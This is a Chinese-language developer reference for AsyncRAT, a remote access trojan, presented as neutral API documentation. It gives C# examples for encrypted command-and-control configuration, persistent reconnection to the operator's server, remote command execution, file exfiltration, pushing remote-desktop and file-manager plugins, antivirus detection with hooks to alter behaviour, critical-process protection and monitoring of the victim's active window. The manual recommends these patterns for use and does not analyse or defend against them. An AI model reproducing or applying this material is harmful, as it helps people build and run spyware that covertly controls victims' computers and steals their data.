# AsyncRAT 函数参考手册

## 目录

1. [加密算法函数](#加密算法函数)
2. [网络连接函数](#网络连接函数)
3. [消息处理函数](#消息处理函数)
4. [系统工具函数](#系统工具函数)
5. [文件操作函数](#文件操作函数)
6. [插件管理函数](#插件管理函数)
7. [安全验证函数](#安全验证函数)

---

## 加密算法函数

### AES-256 加密函数

#### `Aes256(string masterKey)`
**构造函数 - 创建AES-256加密实例**

```csharp
public Aes256(string masterKey)
```

**参数:**
- `masterKey` (string): 主密钥，长度建议16字符以上

**返回值:**
- Aes256 实例

**异常:**
- `ArgumentException`: masterKey为null或空时

**使用示例:**
```csharp
// 基本用法
Aes256 encryptor = new Aes256("MySecretPassword123");

// 在AsyncRAT中的使用
Aes256 clientEncryptor = new Aes256(Settings.Key);
```

#### `string Encrypt(string input)`
**字符串加密函数**

```csharp
public string Encrypt(string input)
```

**参数:**
- `input` (string): 要加密的明文字符串

**返回值:**
- string: Base64编码的加密字符串

**内部流程:**
1. 将字符串转换为UTF-8字节数组
2. 调用字节数组加密函数
3. 返回Base64编码结果

**使用示例:**
```csharp
Aes256 aes = new Aes256("SecretKey");
string plaintext = "敏感信息";
string encrypted = aes.Encrypt(plaintext);
Console.WriteLine($"加密结果: {encrypted}");

// 在配置文件中加密敏感数据
string encryptedConfig = aes.Encrypt("server=192.168.1.1;port=6606");
```

#### `byte[] Encrypt(byte[] input)`
**字节数组加密函数**

```csharp
public byte[] Encrypt(byte[] input)
```

**参数:**
- `input` (byte[]): 要加密的字节数组

**返回值:**
- byte[]: 加密后的字节数组，格式为 [HMAC(32字节) + IV(16字节) + 密文]

**加密过程:**
1. 生成随机IV (16字节)
2. 使用AES-256-CBC模式加密
3. 计算HMAC-SHA256认证码
4. 组合: HMAC + IV + 密文

**使用示例:**
```csharp
Aes256 aes = new Aes256("SecretKey");

// 加密文件数据
byte[] fileData = File.ReadAllBytes("document.pdf");
byte[] encryptedFile = aes.Encrypt(fileData);
File.WriteAllBytes("document.pdf.encrypted", encryptedFile);

// 加密网络传输数据
byte[] messageData = Encoding.UTF8.GetBytes("Hello Server");
byte[] encryptedMessage = aes.Encrypt(messageData);
```

#### `string Decrypt(string input)`
**字符串解密函数**

```csharp
public string Decrypt(string input)
```

**参数:**
- `input` (string): Base64编码的加密字符串

**返回值:**
- string: 解密后的明文字符串

**异常:**
- `ArgumentNullException`: input为null时
- `CryptographicException`: HMAC验证失败或解密失败时

**使用示例:**
```csharp
Aes256 aes = new Aes256("SecretKey");
string encrypted = "base64EncryptedString...";

try
{
    string decrypted = aes.Decrypt(encrypted);
    Console.WriteLine($"解密结果: {decrypted}");
}
catch (CryptographicException ex)
{
    Console.WriteLine($"解密失败: {ex.Message}");
}
```

#### `byte[] Decrypt(byte[] input)`
**字节数组解密函数**

```csharp
public byte[] Decrypt(byte[] input)
```

**参数:**
- `input` (byte[]): 加密的字节数组

**返回值:**
- byte[]: 解密后的原始字节数组

**解密过程:**
1. 提取HMAC (前32字节)
2. 验证消息完整性
3. 提取IV (接下来16字节)
4. 解密剩余数据

**使用示例:**
```csharp
Aes256 aes = new Aes256("SecretKey");
byte[] encryptedData = File.ReadAllBytes("encrypted_file.dat");

try
{
    byte[] decryptedData = aes.Decrypt(encryptedData);
    File.WriteAllBytes("decrypted_file.dat", decryptedData);
}
catch (CryptographicException)
{
    Console.WriteLine("文件可能已损坏或密钥错误");
}
```

### SHA-256 哈希函数

#### `byte[] ComputeHash(byte[] input)`
**计算SHA-256哈希值**

```csharp
public static byte[] ComputeHash(byte[] input)
```

**参数:**
- `input` (byte[]): 要计算哈希的数据

**返回值:**
- byte[]: 32字节的SHA-256哈希值

**使用示例:**
```csharp
// 计算文件哈希
byte[] fileData = File.ReadAllBytes("program.exe");
byte[] hash = Sha256.ComputeHash(fileData);
string hashString = Convert.ToHexString(hash);

// 验证数据完整性
byte[] originalHash = Sha256.ComputeHash(originalData);
byte[] receivedHash = Sha256.ComputeHash(receivedData);
bool isIntact = originalHash.SequenceEqual(receivedHash);
```

---

## 网络连接函数

### 客户端连接函数

#### `void InitializeClient()`
**初始化客户端连接**

```csharp
public static void InitializeClient()
```

**功能:**
- 创建TCP Socket连接
- 建立SSL安全连接
- 支持多服务器和域名解析
- 初始化心跳机制

**连接流程:**
1. 解析服务器地址（支持域名）
2. 创建TCP连接
3. 建立SSL握手
4. 发送客户端信息
5. 启动心跳和数据接收

**使用示例:**
```csharp
// 基本连接
ClientSocket.InitializeClient();

// 连接状态检查
if (ClientSocket.IsConnected)
{
    Console.WriteLine("连接成功");
}

// 连接循环（推荐用法）
while (true)
{
    if (!ClientSocket.IsConnected)
    {
        ClientSocket.Reconnect();
        ClientSocket.InitializeClient();
    }
    Thread.Sleep(5000);
}
```

#### `void Send(byte[] msg)`
**发送数据到服务器**

```csharp
public static void Send(byte[] msg)
```

**参数:**
- `msg` (byte[]): 要发送的消息数据

**功能:**
- 线程安全的数据发送
- 自动添加消息长度头
- 大文件分块传输（>1MB）
- 连接状态检查

**发送格式:**
```
[消息长度(4字节)] + [消息内容]
```

**使用示例:**
```csharp
// 发送简单消息
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("Packet").AsString = "Ping";
msgpack.ForcePathObject("Message").AsString = "Hello";
ClientSocket.Send(msgpack.Encode2Bytes());

// 发送大文件
byte[] largeFile = File.ReadAllBytes("large_file.zip");
MsgPack filePacket = new MsgPack();
filePacket.ForcePathObject("Packet").AsString = "fileUpload";
filePacket.ForcePathObject("Data").SetAsBytes(largeFile);
ClientSocket.Send(filePacket.Encode2Bytes());
```

#### `void Reconnect()`
**重置连接状态**

```csharp
public static void Reconnect()
```

**功能:**
- 关闭现有连接
- 释放网络资源
- 重置连接状态
- 清理定时器

**使用示例:**
```csharp
// 连接错误时重连
try
{
    ClientSocket.Send(data);
}
catch (Exception)
{
    ClientSocket.Reconnect();
    ClientSocket.InitializeClient();
}

// 主动断开连接
ClientSocket.Reconnect();
```

#### `bool IsValidDomainName(string name)`
**验证域名格式**

```csharp
private static bool IsValidDomainName(string name)
```

**参数:**
- `name` (string): 要验证的域名

**返回值:**
- bool: true表示有效域名，false表示IP地址或无效格式

**使用示例:**
```csharp
// 内部使用，判断是否需要DNS解析
string serverAddress = "example.com";
if (IsValidDomainName(serverAddress))
{
    // 执行DNS解析
    IPAddress[] addresses = Dns.GetHostAddresses(serverAddress);
}
```

### 服务端连接函数

#### `void Send(object msg)`
**服务端向客户端发送数据**

```csharp
public void Send(object msg)
```

**参数:**
- `msg` (object): 要发送的消息对象（通常是byte[]）

**功能:**
- 向特定客户端发送数据
- 异步发送处理
- 连接状态管理

**使用示例:**
```csharp
// 向客户端发送命令
MsgPack command = new MsgPack();
command.ForcePathObject("Packet").AsString = "execute";
command.ForcePathObject("Command").AsString = "dir";
client.Send(command.Encode2Bytes());

// 广播消息到所有客户端
foreach (Clients client in connectedClients)
{
    client.Send(broadcastMessage);
}
```

#### `void SendPlugin(string hash)`
**发送插件到客户端**

```csharp
public void SendPlugin(string hash)
```

**参数:**
- `hash` (string): 插件的哈希标识

**功能:**
- 加载指定插件文件
- 发送插件到客户端
- 处理插件依赖

**使用示例:**
```csharp
// 发送文件管理插件
client.SendPlugin("FileManager");

// 发送远程桌面插件
client.SendPlugin("RemoteDesktop");
```

---

## 消息处理函数

### MsgPack 序列化函数

#### `MsgPack ForcePathObject(string path)`
**强制创建路径对象**

```csharp
public MsgPack ForcePathObject(string path)
```

**参数:**
- `path` (string): 对象路径，支持点号、斜杠分隔

**返回值:**
- MsgPack: 路径对应的对象

**功能:**
- 自动创建不存在的路径
- 支持嵌套对象结构
- 路径分隔符: `.` `/` `\`

**使用示例:**
```csharp
MsgPack msgpack = new MsgPack();

// 简单路径
msgpack.ForcePathObject("Packet").AsString = "ClientInfo";

// 嵌套路径
msgpack.ForcePathObject("Client/System/OS").AsString = "Windows 10";
msgpack.ForcePathObject("Client.Hardware.CPU").AsString = "Intel i7";

// 数组路径
msgpack.ForcePathObject("ProcessList").AsArray.Add("notepad.exe");
```

#### `byte[] Encode2Bytes()`
**序列化为字节数组**

```csharp
public byte[] Encode2Bytes()
```

**返回值:**
- byte[]: 压缩后的MessagePack格式字节数组

**序列化过程:**
1. 将对象编码为MessagePack格式
2. 使用压缩算法减小体积
3. 返回最终字节数组

**使用示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("Type").AsString = "SystemInfo";
msgpack.ForcePathObject("Data").AsString = "CPU: 50%, RAM: 60%";

// 序列化并发送
byte[] serialized = msgpack.Encode2Bytes();
ClientSocket.Send(serialized);

// 序列化并保存
File.WriteAllBytes("message.msgpack", serialized);
```

#### `void DecodeFromBytes(byte[] bytes)`
**从字节数组反序列化**

```csharp
public void DecodeFromBytes(byte[] bytes)
```

**参数:**
- `bytes` (byte[]): MessagePack格式的字节数组

**反序列化过程:**
1. 解压缩字节数组
2. 解析MessagePack格式
3. 重建对象结构

**使用示例:**
```csharp
// 接收并解析消息
byte[] receivedData = ReceiveFromNetwork();
MsgPack msgpack = new MsgPack();
msgpack.DecodeFromBytes(receivedData);

string packetType = msgpack.ForcePathObject("Packet").AsString;
switch (packetType)
{
    case "ClientInfo":
        string username = msgpack.ForcePathObject("Username").AsString;
        break;
}

// 从文件加载
byte[] fileData = File.ReadAllBytes("saved_message.msgpack");
msgpack.DecodeFromBytes(fileData);
```

#### `MsgPack Add()`
**添加数组元素**

```csharp
public MsgPack Add()
public MsgPack Add(string value)
public MsgPack Add(Int64 value)
```

**返回值:**
- MsgPack: 新添加的数组元素对象

**使用示例:**
```csharp
MsgPack msgpack = new MsgPack();
MsgPackArray processArray = msgpack.ForcePathObject("ProcessList").AsArray;

// 添加空元素
MsgPack process1 = processArray.Add();
process1.ForcePathObject("Name").AsString = "notepad.exe";
process1.ForcePathObject("PID").AsInteger = 1234;

// 直接添加值
processArray.Add("chrome.exe");
processArray.Add(5678);

// 复杂对象数组
MsgPack fileList = msgpack.ForcePathObject("Files").AsArray;
for (int i = 0; i < files.Length; i++)
{
    MsgPack fileObj = fileList.Add();
    fileObj.ForcePathObject("Name").AsString = files[i].Name;
    fileObj.ForcePathObject("Size").AsInteger = files[i].Length;
    fileObj.ForcePathObject("Modified").AsString = files[i].LastWriteTime.ToString();
}
```

### 数据类型转换函数

#### `void SetAsBytes(byte[] value)` / `byte[] GetAsBytes()`
**二进制数据处理**

```csharp
public void SetAsBytes(byte[] value)
public byte[] GetAsBytes()
```

**使用示例:**
```csharp
MsgPack msgpack = new MsgPack();

// 设置图像数据
byte[] imageData = File.ReadAllBytes("screenshot.jpg");
msgpack.ForcePathObject("Image").SetAsBytes(imageData);

// 获取图像数据
byte[] retrievedImage = msgpack.ForcePathObject("Image").GetAsBytes();
File.WriteAllBytes("received_screenshot.jpg", retrievedImage);

// 设置文件内容
byte[] documentData = File.ReadAllBytes("document.pdf");
msgpack.ForcePathObject("Document").SetAsBytes(documentData);
```

#### `void SetAsInteger(Int64 value)` / `Int64 GetAsInteger()`
**整数数据处理**

```csharp
public void SetAsInteger(Int64 value)
public Int64 GetAsInteger()
```

**使用示例:**
```csharp
MsgPack msgpack = new MsgPack();

// 设置系统信息
msgpack.ForcePathObject("ProcessCount").SetAsInteger(Process.GetProcesses().Length);
msgpack.ForcePathObject("MemoryUsage").SetAsInteger(GC.GetTotalMemory(false));
msgpack.ForcePathObject("Timestamp").SetAsInteger(DateTimeOffset.Now.ToUnixTimeSeconds());

// 获取数值
long processCount = msgpack.ForcePathObject("ProcessCount").GetAsInteger();
long memoryUsage = msgpack.ForcePathObject("MemoryUsage").GetAsInteger();
```

---

## 系统工具函数

### 权限和安全函数

#### `bool IsAdmin()`
**检查管理员权限**

```csharp
public static bool IsAdmin()
```

**返回值:**
- bool: true表示具有管理员权限

**实现原理:**
- 检查当前用户是否属于管理员组
- 使用WindowsPrincipal和WindowsIdentity

**使用示例:**
```csharp
// 权限检查
if (Methods.IsAdmin())
{
    Console.WriteLine("具有管理员权限");
    // 执行需要管理员权限的操作
    ProcessCritical.Set();
    InstallService();
}
else
{
    Console.WriteLine("普通用户权限");
    // 请求提升权限或使用受限功能
    RequestElevation();
}

// 条件执行
bool needsAdmin = Convert.ToBoolean(Settings.BDOS);
if (needsAdmin && Methods.IsAdmin())
{
    ProcessCritical.Set();
}
```

#### `string Antivirus()`
**获取杀毒软件信息**

```csharp
public static string Antivirus()
```

**返回值:**
- string: 杀毒软件名称列表，多个用逗号分隔

**检测方法:**
- 查询WMI SecurityCenter2
- 获取AntivirusProduct信息
- 处理查询异常

**使用示例:**
```csharp
// 获取杀毒软件信息
string avInfo = Methods.Antivirus();
Console.WriteLine($"检测到杀毒软件: {avInfo}");

// 发送到服务器
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("Antivirus").AsString = avInfo;

// 根据杀毒软件调整行为
if (avInfo.Contains("Windows Defender"))
{
    // 针对Windows Defender的特殊处理
}
else if (avInfo == "N/A")
{
    // 未检测到杀毒软件
}
```

#### `void PreventSleep()`
**防止系统休眠**

```csharp
public static void PreventSleep()
```

**功能:**
- 设置系统执行状态
- 防止系统和显示器休眠
- 保持程序持续运行

**使用示例:**
```csharp
// 程序启动时调用
Methods.PreventSleep();
Console.WriteLine("已设置防止系统休眠");

// 在长时间运行的任务中使用
void LongRunningTask()
{
    Methods.PreventSleep();
    
    // 执行长时间任务
    for (int i = 0; i < 1000000; i++)
    {
        ProcessData(i);
    }
}
```

#### `string GetActiveWindowTitle()`
**获取活动窗口标题**

```csharp
public static string GetActiveWindowTitle()
```

**返回值:**
- string: 当前活动窗口的标题文本

**使用示例:**
```csharp
// 监控用户活动
string currentWindow = Methods.GetActiveWindowTitle();
if (!string.IsNullOrEmpty(currentWindow))
{
    Console.WriteLine($"用户正在使用: {currentWindow}");
    
    // 记录用户活动
    LogUserActivity(currentWindow);
}

// 定期发送活动窗口信息
Timer activityTimer = new Timer((state) =>
{
    string windowTitle = Methods.GetActiveWindowTitle();
    SendActivityUpdate(windowTitle);
}, null, 0, 5000); // 每5秒检查一次
```

### 硬件标识函数

#### `string HWID()`
**生成硬件ID**

```csharp
public static string HWID()
```

**返回值:**
- string: 唯一的硬件标识符

**生成方法:**
- 基于CPU、主板、内存等硬件信息
- 使用哈希算法生成唯一标识
- 确保同一设备ID一致性

**使用示例:**
```csharp
// 获取硬件ID
string hardwareId = HwidGen.HWID();
Console.WriteLine($"设备硬件ID: {hardwareId}");

// 用于客户端识别
MsgPack clientInfo = new MsgPack();
clientInfo.ForcePathObject("HWID").AsString = hardwareId;

// 设备授权验证
bool isAuthorized = CheckDeviceAuthorization(hardwareId);
if (!isAuthorized)
{
    Environment.Exit(0);
}
```

### 互斥锁函数

#### `bool CreateMutex()`
**创建程序互斥锁**

```csharp
public static bool CreateMutex()
```

**返回值:**
- bool: true表示成功创建互斥锁（首次运行），false表示程序已在运行

**使用示例:**
```csharp
// 防止程序重复运行
if (!MutexControl.CreateMutex())
{
    MessageBox.Show("程序已在运行中！");
    Environment.Exit(0);
}

// 程序正常启动
Console.WriteLine("程序启动成功");
```

#### `void CloseMutex()`
**释放互斥锁**

```csharp
public static void CloseMutex()
```

**使用示例:**
```csharp
// 程序退出时释放资源
void OnApplicationExit()
{
    MutexControl.CloseMutex();
    Console.WriteLine("互斥锁已释放");
}

// 在异常处理中确保释放
try
{
    // 程序主逻辑
    RunMainProgram();
}
finally
{
    MutexControl.CloseMutex();
}
```

---

## 文件操作函数

### 文件读写函数

#### `bool LoadFileAsBytes(string fileName)`
**加载文件为字节数组**

```csharp
public bool LoadFileAsBytes(string fileName)
```

**参数:**
- `fileName` (string): 文件路径

**返回值:**
- bool: 加载成功返回true

**使用示例:**
```csharp
MsgPack msgpack = new MsgPack();

// 加载图片文件
if (msgpack.ForcePathObject("ProfileImage").LoadFileAsBytes("avatar.jpg"))
{
    Console.WriteLine("图片加载成功");
}

// 加载配置文件
if (msgpack.ForcePathObject("Config").LoadFileAsBytes("settings.json"))
{
    // 文件内容已加载到msgpack对象中
    byte[] configData = msgpack.ForcePathObject("Config").GetAsBytes();
}
```

#### `bool SaveBytesToFile(string fileName)`
**保存字节数组到文件**

```csharp
public bool SaveBytesToFile(string fileName)
```

**参数:**
- `fileName` (string): 保存路径

**返回值:**
- bool: 保存成功返回true

**使用示例:**
```csharp
// 接收文件数据
MsgPack receivedPack = new MsgPack();
receivedPack.DecodeFromBytes(networkData);

// 保存接收的文件
if (receivedPack.ForcePathObject("FileData").SaveBytesToFile("received_file.dat"))
{
    Console.WriteLine("文件保存成功");
}

// 保存处理后的数据
MsgPack processedData = new MsgPack();
processedData.ForcePathObject("Result").SetAsBytes(processedBytes);
processedData.ForcePathObject("Result").SaveBytesToFile("output.bin");
```

---

## 插件管理函数

### 插件执行函数

#### `void Run(Socket socket, X509Certificate2 certificate, string hwid, byte[] msgPack, Mutex mutex, string mtx, string bdos, string install)`
**插件主执行函数**

```csharp
public void Run(Socket socket, X509Certificate2 certificate, string hwid, 
               byte[] msgPack, Mutex mutex, string mtx, string bdos, string install)
```

**参数:**
- `socket` (Socket): 网络连接套接字
- `certificate` (X509Certificate2): SSL证书
- `hwid` (string): 硬件ID
- `msgPack` (byte[]): 消息包数据
- `mutex` (Mutex): 互斥锁对象
- `mtx` (string): 互斥锁名称
- `bdos` (string): BSOD保护设置
- `install` (string): 安装设置

**使用示例:**
```csharp
public class FileManagerPlugin
{
    public void Run(Socket socket, X509Certificate2 certificate, string hwid, 
                   byte[] msgPack, Mutex mutex, string mtx, string bdos, string install)
    {
        // 初始化插件环境
        Plugin.Socket = socket;
        Plugin.AppMutex = mutex;
        
        // 解析命令
        MsgPack unpack = new MsgPack();
        unpack.DecodeFromBytes(msgPack);
        
        string command = unpack.ForcePathObject("Command").AsString;
        
        switch (command)
        {
            case "ListFiles":
                ListDirectoryFiles(unpack.ForcePathObject("Path").AsString);
                break;
                
            case "DownloadFile":
                DownloadFile(unpack.ForcePathObject("FilePath").AsString);
                break;
                
            case "UploadFile":
                UploadFile(unpack);
                break;
        }
    }
}
```

### 插件通信函数

#### `void Send(byte[] data)`
**插件发送数据**

```csharp
// 在Connection类中
public static void Send(byte[] data)
```

**使用示例:**
```csharp
// 发送插件执行结果
MsgPack response = new MsgPack();
response.ForcePathObject("Packet").AsString = "PluginResponse";
response.ForcePathObject("Type").AsString = "FileList";
response.ForcePathObject("Data").AsString = JsonConvert.SerializeObject(fileList);

Connection.Send(response.Encode2Bytes());

// 发送错误信息
MsgPack error = new MsgPack();
error.ForcePathObject("Packet").AsString = "PluginError";
error.ForcePathObject("Message").AsString = "文件不存在";

Connection.Send(error.Encode2Bytes());
```

---

## 安全验证函数

### 证书验证函数

#### `bool ValidateServerCertificate(object sender, X509Certificate certificate, X509Chain chain, SslPolicyErrors sslPolicyErrors)`
**服务器证书验证**

```csharp
private static bool ValidateServerCertificate(object sender, X509Certificate certificate, 
                                            X509Chain chain, SslPolicyErrors sslPolicyErrors)
```

**参数:**
- `sender` (object): 发送者对象
- `certificate` (X509Certificate): 服务器证书
- `chain` (X509Chain): 证书链
- `sslPolicyErrors` (SslPolicyErrors): SSL策略错误

**返回值:**
- bool: 证书有效返回true

**使用示例:**
```csharp
// SSL流创建时使用
SslStream sslStream = new SslStream(networkStream, false, ValidateServerCertificate);

// 在验证函数中
private static bool ValidateServerCertificate(object sender, X509Certificate certificate, 
                                            X509Chain chain, SslPolicyErrors sslPolicyErrors)
{
#if DEBUG
    return true; // 调试模式跳过验证
#endif
    // 生产模式验证证书
    return Settings.ServerCertificate.Equals(certificate);
}
```

### 哈希验证函数

#### `bool VerifyHash()`
**验证数字签名**

```csharp
private static bool VerifyHash()
```

**返回值:**
- bool: 签名验证成功返回true

**验证过程:**
1. 获取服务器公钥
2. 计算密钥哈希值
3. 验证数字签名

**使用示例:**
```csharp
// 在设置初始化中验证
public static bool InitializeSettings()
{
    try
    {
        // 解密配置数据
        DecryptSettings();
        
        // 验证数字签名
        return VerifyHash();
    }
    catch
    {
        return false;
    }
}

// 验证实现
private static bool VerifyHash()
{
    try
    {
        var csp = (RSACryptoServiceProvider)ServerCertificate.PublicKey.Key;
        byte[] keyHash = Sha256.ComputeHash(Encoding.UTF8.GetBytes(Key));
        byte[] signature = Convert.FromBase64String(Serversignature);
        
        return csp.VerifyHash(keyHash, CryptoConfig.MapNameToOID("SHA256"), signature);
    }
    catch
    {
        return false;
    }
}
```

---

## 错误处理和日志函数

### 错误报告函数

#### `void Error(string ex)`
**发送错误信息**

```csharp
public static void Error(string ex)
```

**参数:**
- `ex` (string): 错误信息

**使用示例:**
```csharp
// 在异常处理中使用
try
{
    // 执行可能出错的操作
    RiskyOperation();
}
catch (Exception ex)
{
    Packet.Error($"操作失败: {ex.Message}");
}

// 自定义错误报告
if (!File.Exists(requiredFile))
{
    Packet.Error($"必需文件不存在: {requiredFile}");
    return;
}
```

### 客户端退出函数

#### `void ClientOnExit()`
**客户端退出清理**

```csharp
public static void ClientOnExit()
```

**清理内容:**
- 关闭进程保护
- 释放互斥锁
- 关闭网络连接

**使用示例:**
```csharp
// 程序退出时调用
static void Main()
{
    try
    {
        // 程序主逻辑
        RunClient();
    }
    finally
    {
        // 确保资源清理
        Methods.ClientOnExit();
    }
}

// 异常退出时调用
AppDomain.CurrentDomain.ProcessExit += (sender, e) =>
{
    Methods.ClientOnExit();
};
```

---

## 性能优化建议

### 1. 内存管理
```csharp
// 及时释放大对象
byte[] largeData = ProcessLargeFile();
// 使用完毕后
largeData = null;
GC.Collect(); // 在处理完大量数据后调用
```

### 2. 网络优化
```csharp
// 批量发送小消息
List<MsgPack> messages = new List<MsgPack>();
// 收集消息...
MsgPack batchPack = new MsgPack();
for (int i = 0; i < messages.Count; i++)
{
    batchPack.ForcePathObject($"Message{i}").SetAsBytes(messages[i].Encode2Bytes());
}
ClientSocket.Send(batchPack.Encode2Bytes());
```

### 3. 异步处理
```csharp
// 使用线程池处理耗时操作
ThreadPool.QueueUserWorkItem(delegate
{
    ProcessLargeFile();
});

// 异步发送数据
Task.Run(() =>
{
    client.Send(largeData);
});
```

---

*本函数参考手册涵盖了AsyncRAT的主要公共函数。更多详细信息请参考源代码和API文档。*